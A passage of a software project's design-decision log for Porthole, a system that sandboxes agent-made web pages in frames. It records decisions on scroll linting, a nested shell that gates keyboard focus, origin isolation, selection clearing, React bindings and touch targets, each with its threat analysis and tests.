   overflow visible: the viewport takes body's `auto`, and body itself doesn't scroll. Both are
   warned now ("body (position: fixed) holds it to one screen …: add body { position: static }
   after those rules"). Where html's overflow isn't visible, body's own overflow decides, as
   before: `html { overflow: hidden } body { position: fixed; inset: 0; overflow: auto }`
   scrolls in body, and isn't warned. Measured on Chromium, Firefox and WebKit (WPE, with the
   audit's extracted libraries; a cross-origin 600x400 frame, a 3,050 px page, twelve wheel
   steps): both held on all three; with html hidden, and with `top: 0; height: 100%; overflow:
   auto` under html hidden, the end is reached on all three, and the rule is silent.
5. **The quirks-mode case is not one in Porthole** (S4). The audit's false warning,
   `html { overflow: hidden } body { height: 100%; overflow: auto }` with no doctype, scrolls
   when the page is its own document in quirks mode (body's 100% is then the frame's). Porthole
   never shows it so: every page, a version's files included, is rendered into the shell's
   `<!doctype html>` document (its head and body imported, `renderDocument`), which stays in
   standards mode. The same page rendered that way is held on all three engines (compatMode
   `CSS1Compat`), so the warning is right there, and the doctype is rightly not read.
6. **Not html's `style=""`** (the re-review, from P106). The shell imports a page's html
   attributes but `style` (`renderDocument`), so `<html style="height: 100%; overflow: hidden">`
   never applies in Porthole's frame: such a page scrolls on Chromium, Firefox and WebKit as the
   shell renders it (held only as a raw document). The rule warned it, and told the agent to edit
   the attribute, which would change nothing; it no longer reads it. Body's and the root's
   `style=""` are imported, and still read.
7. **The budget test has the minute its neighbours have** (S5), as do the two timing tests in
   `check.test.ts` (one took 5.5 s, past the default 5 s, at a load of 23): their own bounds are
   what they check.

**Why.** P106's rule is advice: whatever a page holds, it should cost what P106 says it costs and
never stop a show or a publish. The fixed body is the one hold the audit found that every engine
agrees on and that has no reading other than "held".

**Rejected.**
- *The root fixed without a height as held too* (the audit's `#root { position: fixed; top: 0;
  width: 100% }`, held on all three engines): a card centered on the screen, `#root { position:
  fixed; top: 50%; left: 50%; transform: … }`, is the same shape and meant to fit; it would be
  warned for nothing. Nor html fixed: not measured, and not seen in pages. Both stay misses.
- *Reading the doctype for quirks mode* (the audit's fix): the page is never in quirks mode in
  Porthole's frames (above); it would trade a right warning for a miss.
- *A cache of decoded sheets for the version* (as before): a sheet two pages link is decoded for
  each now, which the version's 8 MiB already bounds; the cache held every linked sheet.

**Limits.** Added to P106's: the root or html fixed without a one-screen height; a fixed body
without one, with its own `overflow: auto`, under an html of `overflow: auto` or `scroll` (body
grows with what it holds, so likely nothing scrolls; taken as scrolling itself, not warned). Where a throw makes a page "not checked", the hold
it may have is said only as that warning.

**Tested.** `test/check.test.ts` (P110): `\ffffff`, `\110000`, `\d800`, `\0` and `\10ffff` in a
class and an id lint and admit; `\ffffff`, `\110000`, `\dfff` and `\0` read as U+FFFD (a
`body.\ffffffx` rule holds a `<body class="�x">`); a fixed body with `top: 0` and no height warned (the message and
the fix), with `inset: 0; overflow: auto` warned, neither under html hidden, a fixed root without
a height not; html's `style="height: 100%; overflow: hidden"` not warned, body's
`style="overflow: hidden"` warned. `test/files.test.ts`: one page linking 400 sheets asks for 32
and decodes 32; of 240 KB each, decodes the 17 that fit 4 MiB, the rest asked for their fewest
characters only; the re-review's two versions of megabytes of CJK CSS (an override past 2 MiB of a
sheet's bytes, and one in a third sheet past 4 MiB of bytes) silent as strings and as bytes; a sheet finder
that throws gives the "wasn't checked" warning; `admitFiles` with `\ffffff` in a linked sheet and
`\110000` on a second page admits it, the hold after the escape found.

**Revisit when** a page's own document is ever shown outside the shell (then quirks mode is real),
or an engine starts counting fixed boxes in what the viewport scrolls.

## P111 · 2026-10-28 · A nested page: Porthole's shell at the framed address, the page its opaque child, and the shell's own activation decides the keyboard and `comments.open` · Superseded by P149

**Context.** P109's focus guard and `comments.open`'s gate ask whether the person, not the page,
moved the keyboard into a frame or clicked in it. In full Chromium a cross-site frame is out of
process, and the host's page sees nothing of a press in it: measured on Chromium 153 (2026-10-28,
not the headless shell Playwright runs by default), no `:active`, no `:hover`, no pointer event past
the frame's edge, only its window blurring with its own activation on, which a page's `focus()`
after the person typed in the host also gives. So a person's real click into a page's field was
taken back every time (the display stopped at the third), and `comments.open` from a real click was
refused within 5 s of any input on the host's page (porthole#53). WebKit keeps these frames in
process (`:active` holds there) and was right. Nothing in the page's realm can be asked instead:
in every mode before this one, the shell's runtime and the page share a document (served, opaque,
the MCP proxy), so whatever the shell would report, the page could post from the same window
(ARCHITECTURE "Trust boundaries" 4, P053).

**Decision.** A config may nest its artifact pages (`nested: true`: domain isolation, artifact
mode). The address the host frames (a ticket's answer, a cookie's reload, an entered address)
answers Porthole's shell alone, a document with no content in it, on the content origin, its script
the only one its CSP runs (by hash), framing and fetching only the origin's sealed files' prefix.
The shell frames the page in a child `<iframe sandbox="allow-scripts">` at the page's sealed address
(P083); the page's answer carries the same sandbox in its CSP, so on a tab of its own it is opaque
too. The page is the served page as before (the shell's runtime and its document), but its origin
is opaque, its storage the runtime's in-memory stand-in, and it hears its parent, the shell, on the
content origin; it never fetches with a cookie. The shell:
- passes every message between the host and the page unchanged, the page's trusted by
  `event.source` alone (its origin is "null"), and drops any the page sends in the shell's own
  namespace (`porthole/shell/`);
- tells the host its own state (`porthole/shell/state`: its transient activation and how long ago
  it turned on, and whether focus is in it), read each animation frame, on its focus and blur, and
  before each message of the page's is passed on. Activation goes up to ancestors, never down: a
  press or key in the page turns the shell's on, and nothing on the host's page does;
- renews the page's sealed address (`<base>__porthole/renew`, same-origin, as P083 asks) and gives
  the page the new one (`porthole/files-renewed`), which the page's own loads can't (an opaque
  origin's are never same-origin).
The host knows a frame is nested from its config only, never from the frame. For such a frame the
focus guard's rule is: the person moved focus in if the shell's activation turned on within the
last second (`SHELL_GESTURE_MS`) and the host's page had no trusted pointerdown or keydown of its
own since; or by Tab, or the host's own move, or (where the engine shows it) a press on the frame
element. No pointer-over or host-wide activation cue counts for it. A move the shell hasn't spoken
of yet waits for its word (it comes at the shell's next frame, after the host heard the move) at
most `SHELL_WAIT_MS` (500 ms), then is taken back. The same signal opens `comments.open`: its
gate's "person in this frame" holds while the shell saw that gesture, or focus is in the frame by
the person's move. An engine whose shell has no `navigator.userActivation` keeps 0.13's rule. A
`storage` event tells the host, once per run, whether the page touched `localStorage` or
`sessionStorage` (the page's word; never a key or a value).

**Threat it re-opens.** (1) A nested page's files are served with
`Cross-Origin-Resource-Policy: cross-origin` and `Access-Control-Allow-Origin: *`, where P081 had
`same-origin`: an opaque page's own loads are cross-origin. Whoever holds the sealed address could
embed or read the files from any page; they could already fetch them with it, and P083 bounds the
address (one version, one viewer, an hour on its own). (2) The page's sealed address opens past its
hour only through the shell's renewal: P083's grace for a running page's own loads (same-origin
only) can't apply, so a module the page loaded keeps an address that ends within the hour (its later
imports fail), where P083 served them till the session's end. (3) The page loses its origin's
storage (an in-memory stand-in, as opaque frames have). (4) A press in the page within 5 s of the
last one turns no activation on: the second move into the frame (after the person went back to the
host's page) is taken back until the activation lapses, or they Tab in. Accepted by the CTO.

**Why.** The shell is a realm the page can't reach, above its frame: the page is a different origin
(opaque), so it has nothing of the shell's (DOM, globals, the window the host hears), and it can
neither navigate it nor post as it. Its activation is the person's gesture in this page and no other.

**Rejected.** A shared shell on one host for every artifact (the per-artifact host stays: decided
with the CTO); the page's runtime reporting its own gestures (the page's word, in the page's realm);
the host's own activation edge (refreshed by the person's typing, so a press in the frame within 5 s
of it is invisible); the pointer's last position on the host's page (it stops at the frame's edge,
measured); consuming activation to see a new edge (it consumes the whole page's, the host's
included).

**Residual.** Assets (`/_blob/`) and Porthole's vendored libraries aren't served to a nested page
yet (the config refuses them). Another page of the set opens in the frame (the shell's `frame-src`
is the sealed prefix) without the navigate events a served page's guard uses (opaque documents get
none): the shell's CSP is the wall, as `frame-src` is for opaque frames (P033). The host's page gets
the keys a person types within the wait for the shell's word on a move it can't judge at once (on a
slow machine, up to 500 ms; measured well under a frame's time on Chromium). A trace's snapshots in
Playwright are evaluations in each frame, as gestures: the browser cases run untraced.

**Tested.** `test/nested.test.ts`: the config's bounds; the page's sandbox (scripts only) and a
static check that `allow-same-origin` appears in no sandbox Porthole writes or serves but a frame's
on an origin of its own, and that every sandbox attribute is written from those lists; the shell's
CSP and document; `/server`: the framed address answers the shell, the page at its sealed address
without a cookie is sandboxed and hears the shell alone, its files' resource policy and CORS, only
the shell renews; the host's rule. `leak/served/nested.spec.ts` on full Chromium (out-of-process
frames), the headless shell, WebKit and Firefox, real input only: the page is an opaque origin at its
sealed address; a real click into its field keeps the keyboard there; its `focus()` as it loads, on a
timer while the person types, right after a click on the host's own button, 1.2, 3 and 4.5 s after
the person paused typing in the host's composer, and 700 ms after the person pressed it and went
back to the composer, is taken back; a marker's click is heard; `comments.open` from a real click
within a second of typing in the host is allowed, and without one refused; a page that says the
shell's words to its parent or to the host's window moves nothing; the host hears storage used.
Negative controls `shell-namespace` (the shell passes its namespace on) and `shell-host-input` (no
quiet host needed) each fail their probe on Chromium, WebKit and Firefox.

**Revisit when** an engine shows the host's page a press in an out-of-process frame, or a page needs
its own storage (then a capability for it, never the content origin's), assets, or libraries.

**Amended after the CTO's review (porthole#54): a stalled shell.** The shell's "since" is when it
saw its activation turn on, not when the press was. Where the page shares the shell's thread
(WebKit; Firefox and Chromium where the frames share a process), a page that holds the thread from
its own click handler pushes that moment past the person's next press and keys on the host's page,
which then pass the "no host input since" check: the page could take the keyboard, or open the
composer, after the person went back to the host. Now the shell looks every 50 ms (an interval as
well as each animation frame), beats to the host as often (`porthole/shell/beat`), and says in each
report how long it went without a look (`gap`). An activation that turns on in a report after the
shell went more than `SHELL_STALL_MS` (100 ms) without a look, or the host heard nothing from it
for longer, is uncertain: no one's gesture (the focus guard takes the move back, `comments.open` is
refused) until it goes off. **Cost:** a page that keeps its thread busy (or a machine that is), in
an engine where it shares the thread with the shell, has a person's real click taken for
uncertain; their next press once the page is idle, or a Tab, gets in (measured on a machine at load
45: Firefox took back one of two rounds of a real click). Two messages a 50 ms per display. **Tested:**
`leak/served/nested.spec.ts` "a shell's activation seen after a stall is no one's gesture until it
goes off" (the host's rule, in the browser's own event loop, on every engine), and
`leak/served/nested-stall.spec.ts` (the race end to end with real input: the page's handler holds
the thread 1.5 s while the person goes back to the composer; on the headless shell it got through
without the check, measured; elsewhere Playwright's input waits the stall out, so that case is no
control's probe); negative control `shell-stall` (the gap ignored).

**Amended after the CTO's review (porthole#54): every file sandboxed.** A nested page's files are on
its shell's origin, so a file a browser can run as a document, opened on a tab of its own (an SVG
or an XML file with a script, "open image in new tab"), must not run there. Every answer below the
sealed prefix carries a CSP sandbox, never `allow-same-origin`: a page's `sandbox allow-scripts`
(opaque); every other file's `default-src 'none'; sandbox` (opaque, nothing runs: P081's inert CSP);
and now a script's too (`sandbox`, where a served script had none). **Tested:**
`test/nested.test.ts` (every type in Porthole's table, opened as a tab opens it: a sandbox, never
`allow-same-origin`), and `leak/served/nested.spec.ts` "a page's SVG or XML file opened on a tab of
its own is an opaque origin…" (each opaque; its script wrote nothing to the shell's origin's
storage); negative control `file-sandbox` (a file without its sandbox).

**Workers in a nested page (the CTO's follow-up #85).** Whether the sandbox on a script's answer
refuses a worker, measured on full Chromium, the headless shell, WebKit and Firefox
(`leak/served/nested-workers.spec.ts`): it refuses none, every outcome the same with it taken out
(the `file-sandbox` control). A worker from a script of the page's own set, classic or module, is
refused on every engine, sandbox or not: a worker's script must be its creator's origin, and a
nested page's is opaque (Chromium throws `SecurityError`, WebKit and Firefox fire `error`). A worker
from a Blob URL starts and answers on every engine, and loads the set's scripts (`importScripts`,
CORS-free) and, on WebKit and Firefox, its modules; Chromium refuses a module worker from a Blob URL
in an opaque document, one that imports nothing included (no script's answer is involved). So no
answer needs its sandbox taken off for a worker, and none is: the narrowest fix (no sandbox on a
`Sec-Fetch-Dest: worker` answer) would fix nothing. The agent manual already teaches workers from
`blob:` URLs only.

## P112 · 2026-10-28 · 0.14's comment UX: what annotations add for a host's comment modes · Accepted; amended by P138

**Context.** Raft's comment design (its modes A–C, a card that follows its mark, a list in document
order, block selection on touch) needs more from `annotate` than 0.13 has. Each addition is the
content's word, as every report is (P053): the host uses it as a hint, never as a permission, and
takes it only while it asked for it. Each item below landed on its own, with its negative control.

- **Escape while selecting text** (P4). In text selection mode an Escape is reported as
  `cancelled`, as it is while picking an element; the key stays the page's (a page that closes its
  own dialog on Escape still does), and the host decides what ends (a pick ends with it, as
  before). The host takes `cancelled` only while it asked for a pick or for text: a page can send
  it, and then only gets the host out of a mode the person can enter again (Raft: mode B ends, its
  drafts kept). Tested: `leak/annotate.spec.ts` "Escape while selecting text is cancelled…";
  negative control `cancel-any-mode` (a cancel with no mode on is heard).
- **Following a mark** (P1). `annotations.track(id | null)`: while the followed mark moves (a
  scroll, a layout change), the frame reports `{ type: "tracked", id, rect }` at most once per
  animation frame. One mark at a time, and only a shown one (`track` throws for another; a `show`
  without it, or `clear`, stops it). The host takes a `tracked` only for the mark it follows, at
  most 60 a second, its box clamped to the frame, outside the bridge's 120 reports a minute (which
  a card that follows its mark would spend in two seconds). It costs a message and a box read per
  frame, only while the host follows a mark. The box is where to put a card, nothing more: a page
  can move it within its frame, as it can draw anything there. Tested: `leak/annotate.spec.ts` "a
  followed mark's box comes as it moves…"; negative control `track-checks` (any mark, any rate).
- **A mark's place** (P2). Each attached result in `anchored` carries `order`: its place among the
  found marks by where it starts in the document, from 0, offscreen marks included (orphans have
  none); a change of place is reported as a move is. The host takes a whole number below the most
  marks a show carries, or drops the report. The page knows where its anchors are anyway; the host
  sorts by it and takes it as nothing more. Tested: `leak/annotate.spec.ts` "every found mark's
  place in the document…"; negative control `order-check` (any number taken).
- **Holding a block** (P3). `start({ text: true, elements: "hold" })`: a finger held still (within
  10 px) for 500 ms on a block selects it, reported as `selected` with an element anchor, as a pick
  is; the click its release makes (and a context menu) never reaches the page. Every other tap, a
  finger that moved, and any mouse are the page's, so the page stays usable while comments are on;
  the mode lasts until the host stops it (a pick ends after one). It makes nothing but `selected`,
  as `elements: true` does; a page can tell a long press happened, as it can tell a selection.
  Tested: `leak/annotate.spec.ts` "holding a block 500 ms selects it…" (the events as the browser
  dispatches them, sent in the frame: a page's realm can send them too, and what comes of them is a
  report, the page's word); negative control `hold-click` (the release's click reaches the page).
- **Whether a page may pass a draft on** (P8). `mayPassOn(config, declaration)`, and
  `host.mayPassOn(declaration)`: true where the page can keep what it is given where others read
  it, knowing whose it is (`db` and `user`, both declared and offered), or reaches the network
  beyond the library CDNs (`anyHttps`, or any origin the config or a capability opens for any kind
  that isn't one of `LIBRARY_CDNS`'s for that kind: a CDN serves published packages by their path,
  and its logs are its operator's, not the page author's). ADOPTING's "no drafts to a page that can
  pass them on" as a function a host calls instead of reading the declaration itself. A pure
  function of the host's own records: `test/pass-on.test.ts` holds each channel alone, and none;
  there is no browser probe for it to fail.
- **A draft-only composer may take focus** (P6). THREAT_MODEL §6 said every view a report opens
  takes no focus; ADOPTING's keyboard section opened a composer focused on `selected`. Now one
  rule in both: in a comment mode the person started themselves (the host's own control), a
  composer their selection opens may take focus with `focusField` if all it can do is save a draft
  (nothing posts, submits or sends from it), the rest of §6's guard holding; any other view a
  report opens takes none. What the page gains by choosing that moment is the person's next keys in
  a draft they see and can discard. As Raft's comment design proposes it (its mode B); Tenny's to
  confirm.
  *Amended after the CTO's review (porthole#54):* `db` alone was missed (a page can store the draft
  where its other readers see it, whoever wrote it), and so were `openLink` (the draft in a URL the
  person opens) and `artifact` (the draft in a new version). The whole vocabulary now: what carries
  what the page puts in it to someone other than the person viewing it counts, wherever the page
  can reach it (the config declares it, and under the runtime with a declaration through a built-in
  family or one the page declared): `db`, `artifact`, `assets`, `openLink`, `sendPrompt`,
  `setModelContext`, `callTool`, `readData`, `subscribeData` (their arguments go to the host's data
  services, which may be someone else's), and `reportError` where errors go to the agent. Not:
  `copyText` and `downloadFile` (the person's own clipboard and disk), `annotate`, `resize` and
  `comments` (the host's own UI; the composer is the person's, under the host's duties), and `user`
  (it only reads). Tested: `test/pass-on.test.ts`, each channel alone.

## P115 · 2026-10-28 · The host clears the page's selection: `annotations.clearSelection()` · Accepted; amended by P121

**Context.** In a comment mode (Raft's web app, Kirby) the person selects words, the host's
composer opens beside them, and they post a comment or add a draft. The selection stays: the
browser keeps drawing it (gray, since focus is in the host's composer) over words that now carry
a mark, until the person clicks in the page. 0.13 and 0.14 give the host no way to clear it;
Kirby asked for one (`selection.clear()`) to call once the selection is used.

**Decision.** `display.annotations.clearSelection()`, beside `start`, `stop`, `show`, `focus`,
`track` and `clear` (a control of the display's annotations, named for what it clears: `clear`
already means every mark). It sends `porthole/annotate.clearSelection` (no params) to the frame,
only where the config declares `annotate` (else it throws, as the others do), and to no frame that
runs later (nothing is kept: a new frame has no selection). The shell then:

- removes the page's selection with `Selection.prototype.removeAllRanges` as it was before content
  ran (taken with the DOM's other functions), on `Document.prototype.getSelection`'s answer, so a
  page that replaced either keeps nothing the host cleared;
- forgets what it held of it: the report waiting for the selection to settle (250 ms), the one it
  last told and its box, and a scroll's follow-up of it. So nothing is told back: the
  `selectionchange` the clear makes finds nothing to report (no `unselected`: the host knows), and
  the same words selected again are a new selection, told as any is;
- changes nothing else: marks (posted and drafts), the active and the followed mark, the mode,
  and an element picked. With nothing selected it is a no-op; it clears in any mode, text
  selection on or not (the host is trusted with the page's view, as it is with `focus`, which
  scrolls it).

There is no highlight of Porthole's own to remove: a settled selection is drawn by the browser
(the shell draws marks, and an outline only while picking).

**Trust.** Host to frame only. The host takes no `clearSelection` from a frame (it is no report);
the shell takes it only from its frame's parent and the host's origins, as every host message
(a page that posts it to its own window is dropped). It gives the page no power it hasn't (but the
page sees the clear, and so when the person was done with its selection: P121): a page
can clear or select its own text at any time, and can select the words again right after (the
host hears that as a selection, while it asked for text). A report the shell posted just before
the clear arrived (a selection that settled in the same moment) still reaches the host after its
call; a host that cares drops a `selected` it gets right after clearing, as it would one it
didn't ask for.

**Rejected.** A `selection` namespace (`display.selection.clear()`, as Kirby wrote it): the
selection is the annotation runtime's (only `annotate` reports it), and one namespace for
annotations is what hosts already hold. Clearing the selection inside `stop()` or `clear()`: a
host stops the mode or redraws its marks for other reasons, with a selection the person still
means to use. Telling the host `unselected` after a clear: it would arrive after the host's own
call, as if the person did it, and a host that opens or closes UI on it would act twice.
Clearing through the page's own `getSelection().removeAllRanges()`: a page (or a library it
loads) that patched it would keep the highlight.

Tested: `test/annotate.test.ts` (sent as it is, after the handshake only, never replayed, throws
without `annotate`; the shell uses the function it took); `leak/annotate.spec.ts` "clearSelection
takes the page's selection away and tells nothing back; marks and drafts stay, the next selection
is told (P115)", on a page that replaced `removeAllRanges`, with no selection, in text mode and with
the mode stopped; `leak/served/nested.spec.ts` "the host's clearSelection reaches the nested page
through its shell (P115)"; negative control `clear-selection` (the page's own `removeAllRanges`, and the
told selection kept: each alone fails the probe, measured on Chromium).

**Revisit when** a host needs the element picked (`elements: true`) or a held block cleared too
(they leave no highlight now), or the MCP Apps spec gains a host-to-view way to clear a selection.

## P114 · 2026-10-28 · A nested page's shell on a label of its own, where nothing else is ever served · Superseded by P149

**Context.** porthole#56 (Ferry's audit of what merged after 0.13.0). P111 rests on the shell
being a realm content can't reach (ARCHITECTURE "Trust boundaries" 4): the host trusts the shell's
word (`porthole/shell/state`: the keyboard rule, `comments.open`), and the shell holds the page's
sealed files' address, a bearer credential (P083). The opaque page can't reach it. But the shell
was served on its scope's content origin, where every other domain-mode display of the scope (an
inline widget, a live widget, an MCP app, an artifact that isn't nested) runs agent-made content
with `allow-same-origin`. Such a display on the host's page is same-origin with the shell: from a
plain artifact or an inline widget of the same scope, `parent.frames[0].document` was the shell,
its page's frame inside it (measured by Ferry on the headless shell, full Chromium and Firefox). So
it could make the shell's word say "the person pressed" (P109's threat back for nested pages) and
take the sealed address. P0 for a host that maps several artifacts to one scope. Nothing refused
the mix: `nested` can't have `storage`, `assets` or `egress.libraries`, so a nested kind beside
other kinds of one scope is the expected layout. The nested suite missed it because each of its
cases had a scope of its own.

**Decision.** The shell's origin hosts nothing but nested pages' shells, their opaque pages, those
pages' files and Porthole's status pages. `/server` holds the rule; it isn't left to how a host
lays out `defineDisplays` or names its scopes.

- **The label.** A nested page is served on `nestedLabelOf(label)`: `porthole-` and 24 base32
  characters (120 bits) of the SHA-256 of `porthole/nested/<the scope's label>`. One per scope:
  every nested page of the scope shares it, as they shared the scope's origin before (only
  Porthole's shell runs there with that origin, and each page is opaque and opens only with its
  own sealed address). Not keyed and not secret: it says nothing the scope's label doesn't, and a
  content Worker of a host's own works it out from the label alone. It is one label under the
  content domain, so its wildcard DNS name, its wildcard certificate and the hosts'
  `frame-src https://*.<domain>` already cover it.
- **What it answers.** The frame's address (`/__porthole/d/<key>`: the shell), the sealed
  prefix (`/__porthole/f/<token>/…`: the page, its files, the renewal, each with a CSP sandbox
  without `allow-same-origin`, P111), and Porthole's status pages and their script. Anything else
  is a 404 there: no clean address, entry, asset (`/_blob/`), library, session check or url-mode
  app. A ticket, cookie or sealed address is good there only for a nested page whose shell's label
  it is; and on the scope's label never for a nested page (its ticket, cookie or sealed address is
  refused there: a 401).
- **No content label is ever one.** The keyed default has no hyphen; every `porthole-` label is
  Porthole's own: `content.name` giving one throws (as a reserved label does), and
  `prefixedName("porthole-")` throws. A shell's label the host reserved (`content.reserved`)
  makes `issue` throw: the request would go to the host's routes.
- **Where the frame is.** `issue` answers the shell's origin for a nested page
  (`FrameLocation.origin`, and its `url`); the host page's checks take it as they take any served
  origin (it matches the content source, it isn't the host's site). `originFor(scope)` and
  `urlOf(scope, path)` stay the scope's: they are where its other displays and its clean addresses
  are.
- **A clean address** (P068) stays on the scope's label: the entry, its code and its session are
  there, as before. Opened for a nested page, the scope's label answers it with a `303` to the
  shell's label (`/__porthole/d/<key>?ticket=<one-time>`): a ticket of its own for the same access
  (viewer, subject, anonymous), good for 60 s, buying what is left of the session, with the path
  below the file set's base the address asked for (`TicketRecord.page`, checked: a relative path,
  no dot segment, no query). The shell's label sets its own session there, so a reload rides on
  it; the scope's label never answers the shell.
- **An entry code is no ticket.** A document's address takes a ticket from `issue` (or a hop)
  only, never an entry code (`TicketRecord.entry`), which opens its entry alone with its own
  browser's nonce. Before, a code could stand in for a ticket at the scope's label's
  `/__porthole/d/`; at the shell's it would have skipped the nonce (an attacker's session planted
  in a victim's frame).
- `configFor` checks that a nested config's `contentOrigins` match a shell's sample origin too.

**Threat it closes.** A same-scope display reading or driving the shell: the shell's word to the
host, its focus and activation, the page's sealed address. A content display is now never
same-origin with any shell (its label is never a `porthole-` one), whatever the host's scopes.

**Limits.** On a tab, a nested page's clean address ends at the shell's document address (with its
spent ticket), not the clean one; a reload rides the shell's session, and after it ends that
address says "This link has been used" where the clean one would sign in again. The hop's ticket is
in a `Location`, as exposed as `issue`'s frame address (P020): one use, a minute. A host that frames
a clean address itself (not `issue`'s location) gets the shell's origin after the hop; with
`createHost` the frame's origin is the location's, so such a host frames `issue`'s location.

**Rejected.**
- A label in the form IDNA reserves (`??--`), which no host's naming can make today (P047): ACME
  CAs (Let's Encrypt) refuse certificates for such names, so a host with a certificate per name
  couldn't serve it. The `porthole-` prefix narrows what a host may name instead (the kit's health
  gate already reserved `porthole-health`).
- A deeper name (`<x>.n.<domain>`): a second wildcard certificate and DNS name for every host.
- A keyed label: a host's own content Worker couldn't work it out without the server's secret, and
  it would hide nothing the scope's label shows.
- A label per page instead of per scope: nothing runs on the shell's origin but the shell, so
  per scope is enough, and its sessions stay per scope as before.
- Refusing other kinds of a nested kind's scope (in `defineDisplays`, or at `issue`): the layout is
  the expected one, and scopes are the host's, not the registry's.
- The shell on the scope's label on a tab only (a clean address): a same-scope page could open it
  in a window it names and reach its realm.

**Adopters.** Every host on `/server` or the host kit: the shell's label is under the content
domain's wildcard, so wildcard DNS and a wildcard certificate need nothing; an edge, a route or a
firewall that matches labels by pattern (`a-*.<domain>`) must let `porthole-*` through to the
content server too. A host whose naming makes `porthole-` labels must change it. A content Worker
of a host's own (Raft's, on 0.13 today) that adopts nested pages serves the shell, the page and
its files on `nestedLabelOf(label)` (`nestedAncestors(<that origin>, <host origins>)`, the shell's
`origin` that origin), answers the frame location with it, serves nothing else there, and never
answers a nested page on the scope's label (ADOPTING "Nested pages").

**Tested.** `test/nested.test.ts` "a nested page's shell on a label of its own (P114)" (the
label, one per scope, under host naming and the keyed default; the scope's label answers no
nested page; the shell's answers nothing else, another display's ticket or sealed address
included; naming and reserved labels); `test/entry.test.ts` "a nested page's clean address
(P114)" (the hop, the page it was entered at, the shell's own session; an attacker's entry code
at the shell's document address opens nothing); `leak/served/nested-siblings.spec.ts`
`[nested-siblings]`: a nested page beside an inline widget and a plain artifact of its scope, which
read each other (the positive control) and nothing of the shell (not its document, no sealed
address, not its page's address); `leak/served/nested.spec.ts`'s first case beside a widget of its
scope; `leak/kit.spec.ts` (through `nodeHost`) and the prod-shape profile (through Caddy's TLS and
CoreDNS): framed by `issue`'s location, and from a clean address. Negative control `shell-label`:
the harness answers the shell's frame address and sealed files on the scope's label (from the
shell's, every mention of its origin made the scope's), and `[nested-siblings]` fails, nothing
else. Measured on the headless shell, full Chromium, WebKit and Firefox (the last two in the
prod-shape profile's browser image).

**Revisit when** a nested page gets storage, assets or libraries (they would be served on the
shell's label: the rule must say what may run there), or a host needs a nested page's shell per
page.

## P116 · 2026-10-28 · A mark's count above the limit is clamped, not refused · Accepted

**Context.** P104 had `checkMarks` throw on a `count` above `ANNOTATION_LIMITS.count` (999), as on
a bad anchor, so one mark refused the whole `show`. The count is a host's data that anyone can
grow: in Ferry, one comment with 999 replies made `annotations.show` throw, the host got
`onHostError({ kind: "annotations" })`, and treated it as fatal (porthole#40).

**Decision.** A whole number above the limit is clamped to it before the mark goes to the frame.
The marker reads "99+" above 99 either way, so nothing a person sees changes, and the page is told
no more than 999, as before. Anything that isn't a whole number from 0 (negative, a fraction,
NaN, Infinity, not a number) still throws: that is a host's bug, not data that grew.

**Rejected (for now).** Dropping only a bad mark rather than refusing the list, and running
`focus`/`start` after a refused `show` (porthole#40's other suggestions): they change what a host
hears about its own bugs; left for their own decision.

Tested: `test/annotate.test.ts` (counts above the limit clamped, the rest refused as before).

## P117 · 2026-10-28 · A draft holds back a tag start it was cut in · Accepted

**Context.** While content streams, the shell draws each partial (`tool-input-partial`) inert as
it has come so far. Cut right after `<` or `</`, the HTML tokenizer emits them as text, so the
draft shows a stray `<` until the next fragment (porthole#16: Ferry's screenshot, a lone `<` under
eight drawn rows, cut just before `<script>`). Agents cut their arguments at arbitrary points.

**Decision.** Before parsing a draft, the shell leaves out a trailing tag start: from the last
`<`, if what follows is empty, `/`, or a letter and no `>` (a tag's name or attributes, which the
tokenizer drops anyway). A `<` that starts no tag (`1 < 2`), a comment, and a `<` with a `>` after
it are drawn as they are. The whole content (`tool-input`) is never trimmed; nothing runs
differently, since a draft runs nothing.

Tested: `test/shell.test.ts` (`<`, `</`, `</di`, inside an attribute, and whole content
unchanged); `leak/react.spec.ts` "content streams through props…" (a draft cut after `</` and
after `<` draws neither).

## P118 · 2026-10-28 · React: `trackedAnnotation` and a handle with `clearSelection` · Accepted; amended by P131, P138

**Context.** Raft's web app (Kirby) shows displays through `PortholeFrame` and `PortholeView`,
which hold the display handle inside: it could not follow a mark (`annotations.track`, P112) or
clear a used selection (`annotations.clearSelection()`, P115), both added to the core in 0.14.

**Decision.** Two additions to both components, the core's calls and nothing more:

- **`trackedAnnotation?: string | null`**, by value, as `annotations` and `focusedAnnotation`
  are: the binding calls `display.annotations.track(id)` when the prop changes and when a display
  is made with it set (a new generation, config or instance), after the marks are shown, so a
  mark and its following can arrive in one render. `null`, or leaving the prop out once it was
  set, calls `track(null)`. The core's semantics hold: an id no shown mark has, or a config
  without `annotate`, is the core's `TypeError`, told to `onHostError` (kind `"annotations"`) and
  never thrown during render; `annotations` without the followed mark stop the following, as the
  core's `show` does, and the binding follows it again when the marks have it back (the prop says
  to follow it; no second error is told while it is off). The `tracked` reports reach the existing
  `onAnnotation`, as every annotation report does (no new callback).
- **A `ref`** holding a `PortholeFrameHandle`, exactly `{ clearSelection(): void }`, through
  React 19's `ref` prop and `useImperativeHandle` (the binding's peer is React 19.2+; no
  `forwardRef`). `clearSelection()` calls `display.annotations.clearSelection()` on the display
  running now; with none (waiting to near the screen, stopped for others, a view's fallback) it
  does nothing. As with the prop, a config without `annotate` is `onHostError`, not a throw. The
  handle is the same object for the component's life; a `PortholeView`'s is its own and reaches
  the frame it draws.

**Rejected.** Exposing the whole `DisplayHandle` through the ref: the binding owns the display's
lifecycle (it is made and destroyed as frames near the screen, stop and run again), and a host
holding it would call into a destroyed display or fight the props (`show`, `start`) the binding
feeds it. `clearSelection` as a prop (a counter to bump): it is an event, not a state, and a ref
says so. A `track` method on the handle: following is state the host keeps (which comment's card
is open), so it is a prop, by value, like the marks.

Tested: `test/react-ssr.test.ts` (the prop's and the handle's types, exactly `clearSelection`;
both render on the server, the ref unset there); `leak/react.spec.ts` "trackedAnnotation follows
its mark through onAnnotation's `tracked`, and null stops it (P118)" (followed on mount, reports
as the frame scrolls, none after `null`, again when set again, an unshown id told as a host error)
and "a ref's clearSelection takes the frame's selection away; nothing without a display (P118)"
(a text selection cleared, a frame not yet running and a config without `annotate`, the ref let
go on unmount).

## P119 · 2026-10-29 · On touch, a marker's hit area is at least 44 by 44 px · Accepted

**Context.** A marker is a bubble about 34 by 18 CSS px (18 by 18 without a number), and the shell
took a press only on that box: a finger a few px off landed on the paragraph under it. Raft's QA
found that on phones a tap on a comment's marker often opened nothing. 44 px is the usual touch
target. This is the hit-area half of porthole#42; checking taps on a real iOS Safari (the hover
redraw) stays open there.

**Decision.** While touch is in use, each marker also takes the pointer in a box of at least 44 by
